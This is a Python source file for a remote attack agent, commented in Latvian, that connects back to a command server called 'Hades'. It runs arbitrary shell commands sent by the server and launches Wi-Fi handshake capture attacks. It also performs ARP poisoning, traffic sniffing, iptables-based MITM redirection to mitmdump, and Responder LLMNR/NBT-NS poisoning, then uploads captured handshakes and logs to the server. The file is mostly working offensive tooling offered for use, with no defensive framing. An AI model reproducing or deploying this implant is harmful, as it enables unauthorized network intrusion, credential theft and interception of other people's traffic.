import socket
import threading
import os
import subprocess
import time
import shutil
import wifi_module
import wifi_engine
import net_module
import requests
from datetime import datetime


# Konfigurācija
SERVER_IP = "192.168.88.232"
SERVER_PORT = 9999
stop_event = threading.Event()
NET_INTERFACE = "eth0"
# Secret key for agent authentication
AGENT_AUTH_KEY = "Cerberus-Secure-Auth-Key-2024"


def upload_to_hades(file_path):
    # Ensure this matches your Flask server IP and PORT (main.py)
    # If your Flask runs on 5500, use 5500. If 5000, use 5000.
    url = f"http://{SERVER_IP}:5500/api/upload"

    try:
        if not os.path.exists(file_path):
            return f"[-] File not found: {file_path}"

        with open(file_path, 'rb') as f:
            files = {'file': f}
            # Sending post request to Flask API
            response = requests.post(url, files=files, timeout=15)

            # Check if server returned a successful status code
            if response.status_code == 200:
                try:
                    return response.json().get('message', 'Success')
                except:
                    return f"[+] Uploaded, but server sent non-JSON response: {response.text[:50]}"
            else:
                return f"[-] Server returned error code: {response.status_code}"

    except Exception as e:
        return f"[-] Upload connection failed: {str(e)}"


def run_cmd(command):
    try:
        # Pievieno errors='replace' vai 'ignore', lai 0x81 un citi baiti neizraisītu avāriju
        return subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT).decode('utf-8', errors='replace')
    except Exception as e:
        return f"[-] Kluda izpildot komandu: {str(e)}"
def cleanup_system():
    """Iztīra sistēmu no vecajiem failiem un kešatmiņas."""
    print("[*] Tīru sistēmu un kešatmiņu...")
    # Dzēšam Python kešatmiņu, lai vienmēr ielādētu svaigu wifi_module.py
    current_dir = os.path.dirname(os.path.abspath(__file__))
    pycache = os.path.join(current_dir, "__pycache__")
    if os.path.exists(pycache):
        shutil.rmtree(pycache)

    # Apturam vecos procesus un dzēšam pagaidu failus
    os.system("sudo killall airodump-ng aireplay-ng 2>/dev/null")
    os.system("sudo rm -f /tmp/live_scan*")
    os.system("sudo rm -f /tmp/scan_results*")
    print("[+] Sistēma sagatavota darbam.")


def handle_terminal(sock, cmd):
    """Izpilda standarta termināļa komandas (ls, ifconfig, utt.)."""
    try:
        # Izmantojam Popen ar timeout, lai komanda "neiesaltu"
        process = subprocess.Popen(cmd, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE, text=True)
        try:
            stdout, stderr = process.communicate(timeout=15)
            res = stdout if stdout else stderr
            sock.sendall(res.encode() if res else b"[+] Izpildits (bez izvades).\n")
        except subprocess.TimeoutExpired:
            process.kill()
            sock.sendall(b"[-] Kluda: Komandas izpildes laiks beidzies.\n")
    except Exception as e:
        sock.sendall(f"[-] Sistēmas kļūda: {str(e)}\n".encode())
def get_gateway():
    try:
        res = run_cmd("ip route show | grep default")
        return res.split()[2]
    except:
        return None
def run_atk(sock, target_id): # Pievienojam sock kā argumentu
    import wifi_module
    import wifi_engine
    import os
    import time

    try:
        # 1. PIESPIEDU APTURĒŠANA
        os.system("sudo killall -9 airodump-ng aireplay-ng")
        time.sleep(1)

        # 2. Datu pārbaude - piekļūstam caur moduli
        if not wifi_module.discovered_networks:
            sock.sendall("[-] Kluda: Saraksts ir tukss! Pagaidi scan datus.\n".encode('utf-8'))
            return

        idx = int(target_id) - 1
        if 0 <= idx < len(wifi_module.discovered_networks):
            target = wifi_module.discovered_networks[idx]
            sock.sendall(f"[*] Trieciens pa {target['ssid']} (CH: {target['chan']})...\n".encode('utf-8'))

            # 3. Izpilde
            res = wifi_engine.attack_wifi(target)

            if isinstance(res, tuple):
                success, message, path = res
                # Ja uzbrukums bija veiksmīgs, saglabājam ceļu uz failu mērķa datos
                if success:
                    wifi_module.discovered_networks[idx]['cap_file'] = path
                sock.sendall(f"{message}\n".encode('utf-8'))
            else:
                sock.sendall(f"[?] Engine atgrieza: {res}\n".encode('utf-8'))
        else:
            sock.sendall(f"[-] Kluda: ID {target_id} nav atrasts.\n".encode('utf-8'))

    except Exception as e:
        sock.sendall(f"[-] Avārija run_atk: {str(e)}\n".encode('utf-8'))
current_target = None
def process_data(sock, data):
    """Apstrādā saņemto komandu no Hades servera."""
    global stop_event, current_target
    parts = data.split()
    if not parts: return
    cmd = parts[0].lower()

    if cmd == "scan":
        print("[*] Sāku skenēšanu...")
        stop_event.clear()
        # Skenēšana iet fonā, lai nebloķētu citas komandas
        threading.Thread(target=wifi_module.scan_wifi_live, args=(sock, stop_event), daemon=True).start()


    elif cmd == "netscan":
        target_to_scan = parts[1] if len(parts) > 1 else None
        sock.sendall(b"[*] Saku skenesanu (rezultati tiks saglabati recon_results.txt)...\n")

        def do_scan():
            # Izsauc uzlaboto netscan, kas saglabā failā
            res = net_module.netscan(target_to_scan)
            sock.sendall(f"\n{res}\n".encode())

        threading.Thread(target=do_scan, daemon=True).start()


    elif cmd == "attack":

        if len(parts) < 2:

            sock.sendall(b"[-] Lietosana: attack <ID>\n")

        else:

            target_id = parts[1]
            print(f"[*] Gatavojos uzbrukumam ID: {target_id}")
            # ŠAJĀ VIETĀ IR JĀPALAIŽ PAVEDIENS!
            threading.Thread(target=run_atk, args=(sock, target_id), daemon=True).start()


    elif cmd == "download":
        if len(parts) < 2:
            sock.sendall(b"[-] Lietosana: download <ID>\n")
        else:
            try:
                idx = int(parts[1]) - 1
                target = wifi_module.discovered_networks[idx]
                # Meklējam failu, ko piesaistījām šim mērķim
                cap_path = target.get('cap_file')
                if cap_path and os.path.exists(cap_path):
                    file_size = os.path.getsize(cap_path)
                    # Sūtām speciālu galveni, lai serveris zina, ka seko fails
                    header = f"FILE_INCOMING|{target['ssid']}_{idx + 1}.cap|{file_size}\n"
                    sock.sendall(header.encode())
                    time.sleep(0.5)  # Mazs delay sinhronizācijai
                    with open(cap_path, 'rb') as f:
                        data = f.read()
                        sock.sendall(data)
                    print(f"[+] Nosūtīts handshake: {cap_path}")
                else:
                    sock.sendall(b"[-] Kluda: Handshake fails nav atrasts. Palaid 'attack' pirms 'download'.\n")
            except Exception as e:
                sock.sendall(f"[-] Kluda lejupielade: {e}\n".encode())


    elif cmd == "stop":
        print("[!] STOP signāls.")
        stop_event.set()
        os.system("sudo killall airodump-ng aireplay-ng 2>/dev/null")
        sock.sendall(b"[*] Visas darbibas apturetas.\n")
    elif cmd == "netscan":
        sock.sendall(b"[*] Mekleju ierices tikla...\n")
        # Palaižam pavedienā, jo nmap var aizņemt laiku
        def do_scan():
            res = net_module.netscan()
            sock.sendall(f"\n{res}\n".encode())

        threading.Thread(target=do_scan, daemon=True).start()






    elif cmd == "spoof":
        if len(parts) < 2:
            sock.sendall(b"[-] Lietosana: spoof <IP>\n")
        else:
            current_target = parts[1]
            # Izsaucam funkciju no moduļa
            gateway = net_module.get_gateway()
            if not gateway:
                sock.sendall(b"[-] Kluda: Nevar noteikt Gateway IP.\n")
                return

            # Ieslēdzam IP pāradresāciju sistēmas līmenī
            os.system("echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward > /dev/null")
            # Notīrām stop eventu, lai pavedieni sāktu darbu
            net_module.stop_event.clear()
            # PALAIŽAM UZBRUKUMU
            # 1. ARP Poisoning pavediens
            threading.Thread(target=net_module.poison_loop, args=(current_target, gateway), daemon=True).start()
            # 2. Sniffing pavediens (izmantojam 'sock', lai sūtītu datus Hades)
            threading.Thread(target=net_module.start_sniffing, args=(sock, current_target), daemon=True).start()
            sock.sendall(f"[+] Uzbrukums pret {current_target} caur {gateway} SĀKTS.\n".encode())




    elif cmd in ["stop", "scapy-stop", "arp-stop"]:
        print("[!] APTURĒŠANAS SIGNĀLS...")
        # 1. Uzstādām stop signālu modulī
        net_module.stop_event.set()
        # 2. Piespiedu kārtā nogalinām sistēmas procesus, ja tādi ir
        os.system("sudo killall arpspoof sslstrip mitmproxy mitmdump 2>/dev/null")
        os.system("sudo echo 0 | sudo tee /proc/sys/net/ipv4/ip_forward > /dev/null")
        os.system("sudo iptables -t nat -F")  # NOTĪRĀM MITM NOTEIKUMUS
        # 4. Atjaunojam tīklu upurim (svarīgi!)
        if current_target:
            gateway = net_module.get_gateway()
            threading.Thread(target=net_module.restore_network, args=(current_target, gateway), daemon=True).start()
            sock.sendall(f"[*] Uzbrukums apturets, tikls {current_target} atjaunots.\n".encode())
            current_target = None  # Notīrām mērķi
        else:
            sock.sendall(b"[*] Visi procesi aptureti.\n")



    elif cmd == "mitm":
        os.system("sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 80 -j REDIRECT --to-port 8080")
        os.system("sudo iptables -t nat -A PREROUTING -i eth0 -p tcp --dport 443 -j REDIRECT --to-port 8080")
        # PALAIŽAM mitmdump fonā
        def start_mitm():
            os.system("mitmdump -q -w mitm_log.cap")  # Saglabā visu plūsmu failā
        threading.Thread(target=start_mitm, daemon=True).start()
        sock.sendall(b"[*] MITMproxy aktivizets. Dati tiek ierakstiti mitm_log.cap\n")

        # --- GET IP COMMAND ---

    elif cmd == "getip":

        try:
            # Use socket to find the actual local IP address
            s_temp = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            s_temp.connect(("8.8.8.8", 80))
            ip_address = s_temp.getsockname()[0]
            s_temp.close()
            sock.sendall(f"[*] Agent Local IP: {ip_address}\n".encode('utf-8'))
        except Exception as e:
            # Fallback to system command if socket fails
            res = run_cmd("hostname -I").split()[0]
            sock.sendall(f"[*] Agent Local IP (fallback): {res}\n".encode('utf-8'))


    # --- RESPONDER INTEGRATION ---

        # --- RESPONDER INTEGRATION ---

    elif cmd == "responder-start":
        sock.sendall(b"[*] Initializing Responder (Poisoning LLMNR/NBT-NS/mDNS)...")
        subprocess.run("sudo fuser -k 80/tcp 445/tcp 53/udp", shell=True)
        subprocess.Popen(["sudo", "python3", "Responder.py", "-I", "eth0", "-rdv"])
        log_file = "responder_logs.txt"
        # -I: Network interface (eth0)
        # -w: Start the WPAD rogue proxy
        # -d: Start the DHCP rogue server
        # Redirecting all output to responder_logs.txt for remote analysis
        cmd_exec = f"sudo responder -I {NET_INTERFACE} -wd > {log_file} 2>&1"
        # Start Responder in a background thread to prevent blocking the agent
        threading.Thread(target=os.system, args=(cmd_exec,), daemon=True).start()
        sock.sendall(f"[+] Responder is active using -wd flags. Monitoring: {log_file}\n".encode())




    elif cmd == "responder-stop":
        os.system("sudo killall responder 2>/dev/null")
        time.sleep(2) # Buffer for file sync

        # Generate English timestamp and rename
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        old_file = "responder_logs.txt"
        timestamped_file = f"responder_{timestamp}.txt"

        if os.path.exists(old_file):
            os.rename(old_file, timestamped_file)
            print(f"[*] Sending {timestamped_file} to server...")
            upload_result = upload_to_hades(timestamped_file)
            sock.sendall(f"[+] Status: {upload_result}\n".encode('utf-8'))
        else:
            sock.sendall(b"[-] No log file found to upload.\n")

    elif cmd == "view-recon":
        # Komanda, lai vienkārši izlasītu txt failu un nosūtītu uz pulti
        if os.path.exists("recon_results.txt"):
            with open("recon_results.txt", "r", encoding='utf-8', errors='replace') as f:
                content = f.read()
                # Pievienojam skaidru sākumu un beigas
                sock.sendall(f"\n=== SAKUMS: RECON_REPORT ===\n{content}\n=== BEIGAS: RECON_REPORT ===\n".encode())
        else:
            sock.sendall(b"[-] Kluda: Fails nav atrasts.\n")




    elif cmd == "download-recon":
        timestamp = time.strftime("%Y%m%d_%H%M%S")
        original_file = "recon_results.txt"
        new_filename = f"recon_{timestamp}.txt"
        if os.path.exists(original_file):
            os.rename(original_file, new_filename)
            status = upload_to_hades(new_filename)
            sock.sendall(f"[+] Recon uploaded as: {new_filename}\n".encode())
        else:
            sock.sendall(b"[-] Error: recon_results.txt not found.\n")

    else:
        # Visas pārējās komandas tiek sūtītas uz termināli
        print(f"[*] Izpildu: {data}")
        threading.Thread(target=handle_terminal, args=(sock, data), daemon=True).start()


def main_loop():
    """Galvenā cilpa savienojuma uzturēšanai."""
    while True:
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                s.connect((SERVER_IP, SERVER_PORT))

                # Send the secret key immediately after connecting
                # Formatting as: AUTH <KEY>
                auth_message = f"AUTH {AGENT_AUTH_KEY}"
                s.sendall(auth_message.encode('utf-8'))

                print(f"[+] Authenticated with Hades server.")

                while True:
                    raw_data = s.recv(8192)
                    if not raw_data:
                        print("[-] Serveris pārtrauca savienojumu.")
                        break

                    data = raw_data.decode('utf-8', errors='ignore').strip()
                    if data:
                        process_data(s, data)
        except Exception as e:
            print(f"[-] Savienojuma kļūda: {e}. Mēģinu vēlreiz pēc 5s...")
            time.sleep(5)


if __name__ == "__main__":
    cleanup_system()
    main_loop()